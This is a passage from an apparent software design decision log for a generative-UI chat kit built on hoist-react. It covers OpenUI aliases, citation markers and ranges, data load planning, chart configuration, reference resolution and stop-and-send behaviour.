`@xh/hoist/cmp/chart/impl/`, and `setSpec()` on `TimeSeriesChartModel` and `CategoryChartModel`.
Use a preview API only when no public API does the job. Apps never import from the kit's `impl`
folders.

**Why.** The kit and hoist-react ship from one team, and the kit is often the first consumer of a
new Hoist layer. Waiting for the layer to go public would hold back the kit, and a public API
fixed too early is harder to change.

**Risks.** A preview API can change in any Hoist release, and the kit's peer range does not stop
an app from taking that release. Run the kit's tests against each new Hoist major before an app
takes it.

**Revisit.** By Hoist v94 at the latest. By then, hoist-react should make each preview API the
kit uses public, or the kit should stop using it.

## D142. An OpenUI alias renames a call, and nothing more

**Status.** Accepted. Amends D122.

**Decision.** `componentAliases` on the OpenUI library options maps more OpenUI names to catalog
components. The parser reads an alias as its component, with the same arguments in the same
order, in any slot that accepts the component. The prompt and the signatures show only the
component's own name. The gate counts a component written by an alias, and the state and actions
treat it as the component.

**Why.** An app that moves to the kit has stored replies written with other names: its own older
names, or those of another OpenUI library. Old threads must keep rendering. An alias that the
model never sees adds nothing to the prompt, which is why D132 rejected alias names for catalog
specs.

**Alternatives.** An alias with its own argument order. D122 keeps the kit's order, and an
order per alias would let two programs read one call two ways. Calls that a parent reads as data,
such as `Col` in another library's `Table`, or `TabItem` in its `Tabs`. A container sees its
children rendered, not their props - see the tab container in D128. Both wait for an app to
show stored content that needs them. A one-time conversion of the stored programs, outside the
kit, may serve better.

## D143. A component can list the sources its document cites

**Status.** Accepted.

**Decision.** `ChatUiComponentSpec.sources` reads the sources an element lists from its props. As
it renders a document, the catalog collects them from each complete, valid element, root first
and then depth first, and passes them to every component as `context.sources`. With
`citationMarkers` on, markers in the markdown and callout components cite them, in a reply with
no source parts. A reply with source parts cites those, as before. The function also gets the document's context, so an app can add data the
props do not hold, such as an excerpt from an earlier tool result.

**Why.** Some apps have the model write its sources as a component of the answer, with markers in
the text above it. Their replies carry no source parts, so the markers cited nothing. Reading the
sources from props, before any element renders, lets a list after the text count, with no
second render.

A reply has one set of citation numbers. Its markers share hover state and the side panel's
active mark by number, so lists and source parts cannot both number markers in one reply.

**Alternatives.** A list that registers its sources as it renders. The text renders first, so it
would need a second render to cite them. A per-reply form of `markdownPlugins`, so that an app's
own citation plugin gets each reply's sources. It gives every plugin a second shape for one case,
and the kit's own markers, cards and source links would not apply. Feeding the listed sources into
the reply's sources list. Nobody asked for it, and the app's list already shows them.

## D144. Citation markers read ranges

**Status.** Accepted. Amends D90.

**Decision.** A citation marker reads a range, such as `[2-3]` or `[2–5]` with an en dash, as
each number in it. A marker can mix ranges and numbers, as in `[1-2, 4]`. It converts only if
every number cites a source, as any marker does. A range that runs backward, or spans more than
20 numbers, stays as written.

**Why.** D90 cut ranges when no app needed them. An app now has stored replies whose markers use
ranges, and it lists its sources in the answer itself (D143). Without ranges, those markers would
show as plain text. The group marker already labels consecutive numbers as "2–5".

**Alternatives.** Leaving ranges to an app's own remark plugin. Its markers would not get the
kit's buttons, cards or source links, and the kit's plugin would leave the same text alone.

## D145. A marker waits as a placeholder while its reply streams

**Status.** Accepted.

**Decision.** While a reply streams, a citation marker whose number cites no source yet renders
as a pending chip. It has the size and text of the live marker, but it is muted and is not a
button. When the source arrives, the live marker replaces it. Once the reply ends, a marker that
still cites no source shows as written, as before. `ChatMarkdownCitations.pending` turns this on,
and the desktop chat sets it while the reply streams. The marker rules do not change: code, links
and footnotes stay as written, and a pending marker of four or more numbers shows one chip.

**Why.** Sources often arrive after the text. They come as source parts at the end of a reply,
or as a list at the end of a document (D143). Markers showed as raw brackets until then, and all
of them turned into chips at the end. Each line reflowed as its brackets shrank to chips. A chip of the
same size holds the layout, and shows the reader that a source is on its way.

**Alternatives.** Leaving raw brackets while the reply streams. It is what the kit did, and it is
the reflow this entry removes. Hiding unresolved markers while the reply streams. The text would
still reflow when they appear, and a marker that never resolves would show up only at the end.

## D146. A component can be kept from the model

**Status.** Accepted.

**Decision.** `ChatUiComponentSpec.sendToModel: false` keeps a component from the model. No
prompt, tool schema, document tool schema or description, example, or OpenUI signature names it,
and so neither does the export, apart from the OpenUI `schema` that the parser needs. The catalog
still parses, checks and renders it everywhere. Its tool stays, with `sendToModel: false`, so
that a chat renders stored calls and never sends the tool. In OpenUI, the component is read as an
alias is (D142): the `schema` defines it and slots accept it. The flag counts in the catalog's
version only when false. The OpenUI root cannot be hidden, and a catalog needs at least one
component that reaches the model. Both throw.

**Why.** An app that moves to the kit has stored replies that use old components. Those replies
must keep rendering, and new replies must use only the current components. Each part of the
prompt that names an old component invites the model to use it.

**Alternatives.** The names `offered`, `includeInCatalog` and `hideFromCatalog`. The component
stays in the catalog, which parses and renders it, so the last two say the wrong thing. And
`ChatToolSpec.sendToModel` already means "send this spec to the model". Hiding single props,
for a component whose old props still render. That is deferred until an app needs it. A prop's
schema both instructs the model and checks its input, so a hidden prop needs two schemas. OpenUI
arguments are positional, so a hidden prop must also come after every visible one.

## D147. Generative UI formats values with Hoist's named formats

**Status.** Accepted.

**Decision.** Every generative UI component takes Hoist's format reference, `FormatRef`, as its
`format`, for numbers and dates. That covers the grid's columns, a view's columns, an artifact's
columns, chart axes and series, stat cards, property tables, record cards, treemaps, progress bars
and sliders. The kit's own concepts go: the `ChatUiNumberFormat` names `currency` and `none`,
`decimals`, and `units`. A scaled format, such as `millions`, takes the place of `units`, and
`precision` takes the place of `decimals`. No old name stays as an alias.

- One schema, `chatUiFormatSchema()`, types every format prop. The model reads a short version of
  Hoist's schema: the names of the type, and these options. For a number, `precision`,
  `unscaledPrecision`, `prefix`, `label`, `withCommas`, `withPlusSign`, `ledger` and `colorSpec`,
  typed as a boolean. For a date, `fmt`. Hoist takes `unscaledPrecision` on `quantity` only, and
  its description says so. Each option has a one-line description. `nullDisplay` and the other options are left out.
- Validation stays Hoist's. The catalog knows the schema by the object `chatUiFormatSchema()`
  returned, as it knows an action schema. For a complete prop, it checks the value with
  `Formats.validate()` and the schema's type, in place of the JSON Schema. So any valid Hoist
  reference passes, including options the schema leaves out. While a prop streams, any name or
  object passes, so the check is never stricter than Hoist's and shows no fallback in between. The
  object branch of the schema does not set `additionalProperties: false`, so a server that checks
  the schema accepts the same options.
- The schema lists the presets of its type registered when it is built. The kit's spec factories
  build their schemas as they run, so an app registers presets before it builds its catalog. The
  catalog's `version` hashes the props schemas, so it changes with the list.
- An empty value shows as an empty string, whatever the format. The kit sets no `nullDisplay`.
- A stat card, a progress bar, a slider and the inline chart's axis keep the kit's compact form,
  as `$48.5B`, for the `number` format alone. Hoist's `quantity` shows `m` and `b` only, from a
  million up, so it does not cover it.
- Hoist's chart APIs take a `FormatRef` for value axes and series, and a date `FormatRef` for a
  time axis, its tooltip and a category axis of dates. The kit passes the model's reference
  through. The inline chart, which builds its own Highcharts config, takes a date format on its
  datetime axis and formats it as the kit's other components do.

**Why.** One format concept, Hoist's, for grids, charts and chat alike. A developer who knows
Hoist's named formats knows the kit's, an app's presets reach the model, and the kit keeps no
format code of its own. A short schema keeps the prompt small, since about a dozen props repeat
it. Hoist's own check keeps a hand-written or stored reference valid wherever Hoist would render
it.

**Alternatives.** Keep `units` beside the format. It would be a second way to scale, and it
scaled some columns of a view and not others by type and format, rules the model could not see.
Add combined names, such as `currencyMillions`. Each mix of prefix and scale would need a name,
and Hoist has a preset for that: an app registers the names it needs. Offer Hoist's full schema to
the model. About 16 options in each format prop would bloat the prompt. Check the format props in
each component's `validate`. Every component, and every app component, would repeat the same
walk over its props, and the JSON Schema would refuse a valid reference before `validate` ran.

## D148. One rule plans every load by reference

**Status.** Accepted.

**Decision.** A component that shows an artifact shows an exact result, or says plainly that it
cannot. It never runs a view over part of a result.

- **One rule.** `planLoad()`, a pure function, decides every load from the view, the artifact,
  the source and the consumer: `inline`, `preview`, `complete`, `top`, `paged` or `refused`. A
  result within the consumer's `maxRows` loads whole, and the view runs in the browser. A larger
  one takes a sort that the source applies, a top within the limit, or both, and never a filter.
  The load hook, the `execute` check and the prompt all call it.
- **Consumers.** A `dataProps` entry names its consumer, `previewGrid`, `fullGrid` or `chart`,
  and its `maxRows`. A grid card plans with the grid's limit, as it expands into the full grid.
  Charts keep their own limit, apart from the grid's. Each is one app-wide default,
  `ChatUiGrid.defaults.maxRows` (50,000) and `ChatUiChart.defaults.maxRows` (5,000), which the
  specs read as they are used, so the load, the checks and the prompt agree.
- **One hook.** `useChatDataLoad()` and `ChatDataLoadModel` own the rules for every consumer,
  built-in or the app's: wait for complete props and for the element to scroll into view, plan,
  lease, apply the view, and release.
- **Leases.** A consumer takes rows with `registry.lease()`. The registry keeps a block while any
  lease on it lives, shares a block in flight, aborts a load when its last lease goes, and drops a
  block with no lease. Cards keep only what they show and release at once, as the message list
  keeps every reply mounted.
- **Exact keys.** A block is the rows of one artifact, column set, sort, offset and limit. Only a
  block with the same key serves a request. Three sources serve one in the browser: inline rows
  that hold the whole result, inline rows in their own order for a request within them, and a
  loaded complete block of every column.
- **Paged browse.** A full grid over a result past its limit pages from a source that `sorts`. A
  header sort loads again from the first row. It stops at `maxRows` loaded rows, and has no Find,
  filter, top or export.
- **The prompt's view of the source.** The catalog builds one prompt for every chat, so it cannot
  see the source each chat holds. `ChatKit.defaults.sourceSorts`, set to match `sorts`, tells the
  reference specs whether a large result can sort. It spans the grid and the charts, so it is a
  kit-wide setting, and a spec's own `sourceSorts` overrides it.
- **Strict responses.** A source returns exactly the rows and every column a request names, or
  the load fails. A changed artifact under the same id drops its blocks.

**Why.** A card loaded 1,000 rows to show 8, and ran the model's sort, filter and top over that
first page, so a large result's view was silently wrong. Loaded rows were never released. Grids and
charts followed different rules, and an app's own component had to rebuild them. One rule in one
hook fixes all three, and lets the model learn in advance which views a result allows.

**Alternatives.**

- An LRU cache of released blocks. It keeps rows nobody shows, and needs a size nobody can pick.
  Release on the last lease is simpler, and a reopened grid loads again.
- An app-wide row bound. `maxRows` per consumer and release already bound what the browser holds,
  to the open views times their limits.
- Covering a request with a loaded superset or range. It mixes column sets and sorts, and makes
  every key check a search. Exact keys, with the three browser sources, cover the cases that
  matter.
- A server-side filter. It needs a filter grammar in the source contract, and a server that runs
  it. A tool filters on the server before it returns the result.
- Paged export. A file of the pages loaded so far is a partial result without its caveat.
- References the app resolves, for apps whose backend announces no artifact. Parked until an app
  needs it. Announced artifacts cover the apps today.

## D149. An XY chart spec beside the time series and category charts

**Status.** Accepted.

**Decision.** `chatUiXYChartSpec()` is the third declarative chart. It draws Hoist's
`XYChartModel`, with one point per row, as a scatter, a bubble or a line.

- **Name.** `xyChart`, with tool `show_xy_chart` and Lang name `XYChart`. The time series and
  category specs take their names from the Hoist models they draw, and so does this one. It
  covers scatter, bubble and line, so `scatterChart` would be too narrow. The default Lang name,
  `upperFirst()` of the catalog name, would give `XyChart`. The kit's default `componentName`
  maps `xyChart` to `XYChart`, to match Hoist's `XYChartModel` and the kit's own type names. An
  app that passes its own `componentName` picks every name.
- **Same seams.** It takes data by reference or inline, and loads through `useChartCardLoad()`
  up to `ChatUiChart.defaults.maxRows`. It expands to `ChatUiXYChartView` by a new `xyChart` side
  panel request. Its props follow the siblings: `xField` and `xAxis` in place of a category or
  date field, and series with `sizeField` and `showLabels`.
- **No key check.** Rows never merge, so two rows with the same x are two points. The card has no
  check for repeated keys.
- **Checks that wait for the data.** A date format on the x axis, and a line at a date, are valid
  only for an x column of dates. `validate` skips those checks unless `xAxis.type` is set, and the
  card runs Hoist's full check once it knows the column types.
- **The legacy `scatter` stays.** The legacy `chart` keeps its `scatter` type. Its description
  does not point to the XY chart.
- **The whole result.** The XY chart states the whole-chart rule, as its siblings do. It cannot
  chart a top of a result by reference over `ChatUiChart.defaults.maxRows`, while the legacy
  `scatter` can. Accepted for now. Revisit if an app asks for a top.

**Why.** Points from a result, with labels, splits and bubble sizes, did not fit the category or
time series chart. Hoist now draws them from a store, so the kit only maps props, as for the
other two. The legacy `scatter` stays because a stored reply that uses it must still render, an
app may not register the XY spec, and the generic description cannot name a spec that may be
absent. The XY description carries the guidance on when to use it.

**Alternatives.**

- A `scatter` type on the category chart. Its rows merge by category, and its x is a category,
  not a number.
- Removing the legacy `scatter`. It breaks stored replies and apps without the XY spec.
- `XyChart`, from the default rule. It is the only place either library spells the name that
  way.
- An alias so that `XyChart` also reads as the XY chart. No stored reply uses it yet.

## D150. The app colors values by column, not the model

**Status.** Accepted.

**Decision.** `ChatUiChart.defaults.valueColors` maps a column name, then a value, to a Hoist chart
color. The time series, category and XY charts apply it, and a spec's `valueColors` option
replaces it.

- **Name.** `valueColors`. Hoist names its maps by what keys them: `splitColors` by split value,
  `categoryColors` by category. The kit's map serves both, keyed by a column's values.
- **Where it applies.** A series split by a listed column takes the column's colors as its
  `splitColors`, unless it colors by sign. A pie, and a chart with one series of columns or bars
  with no split and no sign colors, take the category column's colors as `categoryColors`. That is
  Hoist's own rule, which it does not export, so the kit keeps a copy. Other category charts set
  none, as Hoist would log the key.
- **Override.** The spec option replaces the default whole, as a spec's `maxRows` does. `{}` turns
  it off. Charts read the default as they draw, and the expanded chart takes the card's colors in
  its request.
- **No model colors.** The model writes no `splitColors` or `categoryColors`. A series `color`
  stays, as before.

**Why.** An app wants a sector or a strategy in one color across every chart and every reply. The
model cannot keep colors stable across replies, and should not spend tokens on them. Keyed by
column, one setting covers a split in any chart, a pie's slices and one series' columns.

**Alternatives.**

- Colors in the props, written by the model. It cannot keep them the same from reply to reply.
- A spec option that merges with the default by column. It saves restating a column, but needs a
  way to drop one. Replace is simpler, and no app has asked for a merge.

## D151. The app sets the split limit

**Status.** Accepted.

**Decision.** `ChatUiChart.defaults.splitLimit`, default 20, sets the most series one `splitBy`
draws in the time series, category and XY charts. A spec's `splitLimit` option replaces it, as
`valueColors` does. The kit writes it into each split series' Hoist `splitLimit`. The footer note
reads the chart model's `splitCounts`, so it names exactly what Hoist drew. The expanded chart
takes the card's limit in its request. The model cannot set it.

**Why.** Hoist already takes a `splitLimit` per series. The kit wrote a fixed 20 into every split
series, so no app could change it. 20 is Hoist's own default.

**Alternatives.**

- A count of the values in the kit, for the note. It must match how Hoist keys a split and which
  rows it counts, and can drift from what Hoist drew.

## D152. The app resolves references once the reply ends

**Status.** Accepted.

**Decision.** `ChatDataSource.resolveAsync({ref, message, signal})` turns a reference the model
wrote into an artifact, or null. The kit asks once for each reference in each message, after the
reply has ended and as a component that shows it first scrolls into view. The registry holds
resolved artifacts under ids of its own, apart from announced ones. A resolved artifact then loads
by the rules of D148.

- **Ended.** A reply has ended when its message is `complete`, `error` or `aborted`, and not
  `metadata.detached`. A paused reply resumes into the same message, and a detached one still runs
  on the server, so neither has ended. A stopped or failed reply resolves, and the app may answer
  null.
- **Per message.** The same reference in two messages resolves twice, as a backend can fix a new
  version of a result in each reply. Components of one message share one resolve. The kit asks
  again only after the registry is cleared for another thread.
- **Own ids, per message.** The registry keeps a resolved artifact under an id of its own, from a
  prefix a model never writes, the message id and the app's id. Two replies that resolve to one
  app id keep their own artifacts and rows, so a later version never changes an earlier reply.
  Every lease, block and side panel request uses the registry's id. Each load request carries the
  `artifact`, so the source reads its own id and `metadata`.
- **Reload.** A reload of the same thread keeps what its remaining messages resolved, with their
  rows, so a side panel that shows one stays. A message keeps its answer only if it has the
  status it had at the resolve, as a failed reply can come back complete. It needs a store that
  saves the kit's message ids, or nothing is kept. Another thread clears them.
- **Announced first.** A reference that names an announced artifact loads it. Apps that announce
  their artifacts see no change.
- **When seen.** The resolve waits for the element to scroll into view, as a load does. An answer
  nobody scrolls to costs no request, and a reopened thread does not resolve every reference at
  once.
- **No correction.** At a tool's `execute`, the reply still streams, so no artifact exists and the
  view checks skip. A view that does not fit reaches the user with the reason.

**Why.** A backend that fixes a result's version only when the reply ends cannot announce an
artifact in a tool result. Without a resolve step, such an app must wrap every reference component
in registry code of its own.

**Alternatives.**

- Resolve as soon as the reply ends, in view or not. It costs a request for answers nobody looks
  at, and a burst of them when a thread reopens.
- First rows in the resolve. The kit can use inline rows only for a request in the result's own
  order, so they would save a request only for an unsorted, unfiltered card.
- Resolved artifacts in the announced id space. A reference equal to an earlier resolved id would
  then skip its own resolve and show the earlier reply's rows.
- One artifact per app id, shared across messages. It shares loaded rows, but a later reply that
  resolves the same id to a new version silently changes what the earlier reply shows.

## D153. Charts pass Hoist's chart config through

**Status.** Accepted.

**Decision.** The time series, category and XY charts open Hoist's chart config to the model and
to the app. The kit's own choices become defaults that either can change.

- **The model.** The props take Hoist's keys, with Hoist's names and shapes: `legend` and
  `tooltip`, and series `id`, `lineWidth`, `dashStyle`, `hidden` and `linkedTo`. A time series
  chart adds `showNavigator`, `rangePresets`, `rebaseFrom`, `collapseGaps` and `crosshair`, a
  category chart `categoryTitle`, and an XY series `marker` and `sizeFormat`. Hoist checks them as
  it checks any config. A series takes its own `id`, so that `linkedTo` can name it.
- **The app.** `ChatUiChart.defaults.timeSeriesChartConfig`, `categoryChartConfig` and
  `xyChartConfig` take a partial Hoist config, or a function of the tier and the props that
  returns one. A spec's `chartConfig` option replaces the default, as `valueColors` does. The app
  can set any key but `store`, such as `contextMenu`, `onPointClick`, `seriesDefaults` and
  `highchartsConfig`. The keys a Hoist model reads only as it is built go in when the kit builds
  it.
- **Order.** The model's props win, then the app's config, then the kit's choices. The kit chooses
  the navigator and the range buttons that fit the data for an expanded time series chart, and no
  category axis title. Highcharts options merge deep, the app's over the kit's. A user's state,
  such as a range, a rebase or a stacking the user picked, wins over the app's config, so a choice
  of none stays none.
- **The switches.** `showRebaseSwitch`, `showTypeSwitch` and `showStackingSwitch` hide the
  toolbar switches of an expanded chart. Each is a model prop, a spec option and an app-wide
  default, in that order.
- **No Highcharts from the model.** The model still writes no `highchartsConfig`, as Highcharts
  reads labels as markup. Only the app's config sets it.

**Why.** Hoist's chart config exists so that a chart can show what its user needs. The kit fixed
part of it: an expanded time series chart always showed a navigator, range buttons and a rebase
switch, and dropped `legend`, `tooltip` and several series keys. Neither an app nor a model could
change that, so an app had no way to meet a user's ask.

**Alternatives.**

- App config over the model's props. It lets an app forbid a setting, but the model then cannot
  meet a user's ask for one chart. An app that must forbid a setting can ask for an option to
  drop that prop from the schema.
- A kit setting per Hoist key. It would repeat Hoist's config, and lag behind it.
- Fewer model props, to keep the prompt short. The three chart schemas grow by about a fifth. The
  app trims a component's description, and a later spec option can drop props an app never wants.

## D155. An answer's caption row takes the app's items

**Status.** Accepted. Amends D139.

**Decision.** `ChatToolSpec.captionItems(part, context)` adds the app's items to the quiet caption
row under an inline call, before View input. `ChatUiAnswerRenderer` takes an optional
`captionItems(catalog, answer, context)`. The catalog sets it on every tool it makes, unless the
document tool has its own. The message list draws the same items in a quiet row under each
component or document of a text part, with the segment and its index among those, as
`documentsOf()` counts them. Only an answer that renders complete gets the items: a call with its
output, or UI in the text that is not streaming, a fallback or a placeholder. A text answer with
no items gets no row. A Hoist button in either row
takes the look of View input, so an app's action needs no styles of its own.

**Why.** An app that acts on each answer, such as adding it to a dashboard, needs its action beside
the answer, with the same hover behavior wherever the answer came from. An answer reaches a reply as
a document tool call, a component tool call or UI in the text. The app owns only the document
tool. The chat adds the catalog's component tools itself, and UI in the text has no tool call at
all, so a spec option alone reaches one of the three.

**Alternatives.**
- The spec option alone. Component and text answers would need a second placement, such as the
  message's action row.
- The spec option and the answer renderer's hook, with no row under text answers. Text answers
  would need a second placement, and they are common in a chat that writes OpenUI Lang.
- Caption items on card and timeline display. Add them when an app needs them.

## D156. Every completed table with rows expands

**Status.** Accepted. Amends D69.

**Decision.** A `chatUiGrid` card shows Expand once its rows are complete, if it has at least one
row and the plan for its full grid is not refused. View Full Table shows in the footer only where
the preview leaves out rows or columns. There is no setting for either.

**Why.** The full grid does more than show the hidden rows. It adds sort, find, a column chooser and
room. Chart cards offer Expand on every completed chart, so a reply with a chart and a small table
offered it on one card and not the other. D69 keeps grids out of the thread, and this does too: the
grid mounts only when the user opens it.

**Alternatives.**

- An app-wide setting, off by default. It leaves every other app with the mismatch.
- View Full Table on every table. It would no longer tell the user that the preview is partial.
- Expand on an empty result, which D69 allowed where columns were hidden. A user could clear a
  filter there, but in most cases the full grid would open with nothing to show.

## D157. A send can stop the reply in progress

**Status.** Accepted.

**Decision.** `ChatModelConfig.sendWhileBusy` says what the composer does with a message sent while
a reply runs. `wait`, the default, keeps Stop in place of Send. `stopAndSend` stops the reply and
starts the next turn in one action. The turn's requests name the stopped run as `stoppedRunId`, and
its user message carries `metadata.stopAndSend`. Only the composer stops a reply. Other calls to
`sendAsync()` must opt in, with `stopAndSend: true`. The chat still sends its normal cancel. Stop
stays beside Send by default, and `showStopWithDraft: false` on the composer shows Send alone.

**Why.** Products differ on a message sent mid-reply. Some queue it, some feed it into the running
turn, and some stop the turn. The backend decides which is possible, so the app chooses, and the
default changes nothing. A named mode leaves room for the others. The mark is on the user message
because a retry or regenerate replaces the reply. A chip or a generative UI button that cut a reply
short would surprise the user, so those still wait.

**Alternatives.**

- A `queue` or `steer` mode now. No app needs one yet. Steering also needs a way to send into a live
  run, which the transport lacks.
- The name "interrupt". The kit uses it for an AG-UI interrupt, which is an agent's question.
- An option to skip the cancel. A redundant cancel does no harm, and it ends the old run if the
  follow-up never arrives.
- Stop a turn before the server reports it. The server might never see the message that the turn
  answers, or might get it after the follow-up. Each fix for that, such as sending both messages,
  broke a retry, an edit or the message's context. So in server mode the draft waits for
  `RUN_STARTED`. In client mode it waits only for the request to go out, because every request holds
  the whole conversation. An option to wait or not would only let an app choose to lose messages.
- Send alone by default. A user with no keyboard could not stop a reply and keep the draft.

## D158. Stopped work merges in the view, not in the messages

**Status.** Accepted.

**Decision.** `mergeStopAndSend` on `ChatMessageList` shows a reply that a follow-up stopped as the
start of the follow-up's reply. The kit fixes what carries over: finished steps, and the text
between them. `getCarriedReplies()` works it out from the stored messages on each render, for a live
and a restored conversation alike. The stored messages never change. It is off by default.

**Why.** An app asked for this. Its server ends the running turn, then starts a new one from the last
checkpoint. Finished steps carry over, and the new answer builds on them. A separate stopped reply
then misleads the user. It reads as an abandoned answer, with results cut off from the answer that
uses them. A server that starts fresh makes no such link, so the separate reply is right there.
Moving the parts between messages would put them under the wrong question in the history that the
model receives, and a reload would have to repeat the move.

**Limits.** These keep the kit's rule that one turn makes one reply:

- The model, the history, the transport and the thread layer know nothing of the merge. Only the
  message list and what it renders do.
- Copy, feedback, Regenerate and the app's own actions concern the follow-up's reply alone.
- Only a reply that a marked follow-up stopped can merge. A plain Stop or a failure never does.

**Cost.** The view of one reply can hold parts of several messages. Part ids, steps, citations and
the screen reader summary must allow for that, and so must a new feature that reads a reply's parts
in the view. Text that the user saw after the last finished step leaves the view. We accept both,
because without the merge each such app must rewrite its transcript, live and on reload.

**Alternatives.**

- A choice per message, from the server. No app has a case for it.
- Merge after a plain Stop too. The user chose to end that turn, and the next message can come much
  later.
- An app callback that picks the parts. Each app would then differ on what a stop leaves behind.
- Leave it to the app. The app that asked had done so, and its live and reloaded views differed.
- Keep two replies, and restyle the stopped one as earlier work. This needs less code, but the steps
  still sit apart from the answer that uses them, above the user's second question.

## D159. An unsent message goes back to the composer when nothing can resend it

**Status.** Accepted.

**Decision.** If a message never reached the server, and the chat has both `allowRetry` and
`allowEdit` off, its text and files go back to the composer, ahead of any newer draft. The message
stays in the transcript as "Not sent", with the reason, until the next send takes its place. A
message that the server may have never goes back.

**Why.** Such a chat gave the user no way to send the message again but to retype it. Where Try Again
or Edit shows, the transcript already holds the way to resend, and a copy in the composer would show
the message twice.

**Alternatives.**

- Return the text in every chat. The user would see it twice, with two ways to send it.
- A setting. The kit already knows whether the chat offers a way to resend.
